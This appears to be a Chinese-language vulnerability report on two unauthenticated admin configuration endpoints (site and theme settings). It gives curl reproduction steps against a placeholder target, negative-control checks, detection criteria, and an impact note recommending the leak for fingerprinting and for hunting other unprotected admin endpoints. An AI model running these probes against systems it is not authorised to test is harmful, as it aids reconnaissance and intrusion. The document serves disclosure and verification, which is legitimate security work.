# /api/admin/settings/{site,theme}/current 后台配置接口未鉴权可匿名读取

## 一句话
`GET /api/admin/settings/site/current` 与 `GET /api/admin/settings/theme/current` 挂在 `/api/admin/` 前缀下却完全免鉴权，
任意匿名请求即 200 返回站点配置。同前缀其余 admin 接口（`/api/admin/settings`、`settings/payment/current`、
`settings/finance/current`）均 401，PUT update 也 401 → 属白名单漏挂的鉴权断层，非整段开放。

## 前置条件
- 无（不需要账号 / Cookie / Authorization）
- 注意区分：这是**读取**面缺失，写面仍受 token 门保护

## 复现
```bash
B=https://<target>
# 1) 命中一：后台站点配置
curl -sS -X GET "$B/api/admin/settings/site/current" -w '\n<%{http_code}>\n'
#   200 {"success":true,"site":{"name":"...","currencies":["USD","EUR"],"default_language":"en"}}
# 2) 命中二：主题配置（排除单点书写错误）
curl -sS -X GET "$B/api/admin/settings/theme/current" -w '\n<%{http_code}>\n'
#   200 {"success":true,"theme":{"current":"...","dark_mode":false,"animations_enabled":true,...}}
# 3) 阴性对照三连（证明是白名单漏挂而不是整段免鉴权）
for p in /api/admin/settings /api/admin/settings/payment/current /api/admin/settings/finance/current; do
  printf '%-44s %s\n' "$p" "$(curl -s -o /dev/null -w '%{http_code}' "$B$p")"; done   # 期望全 401
# 4) 写侧口径（应被拦，据此把影响限定为读）
curl -sS -X PUT "$B/api/admin/settings/site/update" -H 'Content-Type: application/json' \
  -d '{"name":"x"}' -w '\n<%{http_code}>\n'      # 期望 401 Access denied. No token provided.
```

## 判据
| 观察 | 含义 |
|---|---|
| 匿名 200 + 配置 JSON（无 Cookie/无 Authorization） | 未鉴权读成立 |
| 两个不同叶子都 200 | 排除单点书写错误 |
| 同前缀兄弟接口 401 / 写方法 401 | 端点级白名单漏配，不是整段失控 |
| 拿低权限 customer token 打其余 admin 接口全 403 | 排除"只校验登录不校验 role"这种误判 |

## 失败 / 易误判
- 全部 200 且返回 SPA HTML → 打到前端兜底，检查 `/api` 前缀与 content-type。
- 全部 401 → 已补鉴权（已修复）。
- 只看一个端点就报 → 必须带同前缀 401 对照，否则无法与"整段开放"区分。
- 有 customer token 时能读到更多字段 → 说明是 role 门缺失，与白名单漏挂是另一类问题，判据需分开。

## 影响
低危纯读：泄露站点名称、支持币种、默认语言、当前主题与前端动画开关等运营配置。
价值在**指纹与横向**：可据此判定产品族、版本构建差异、币种与语言覆盖，进而挑选其它未挂鉴权的 admin 叶子（本类实现常见成组遗漏）。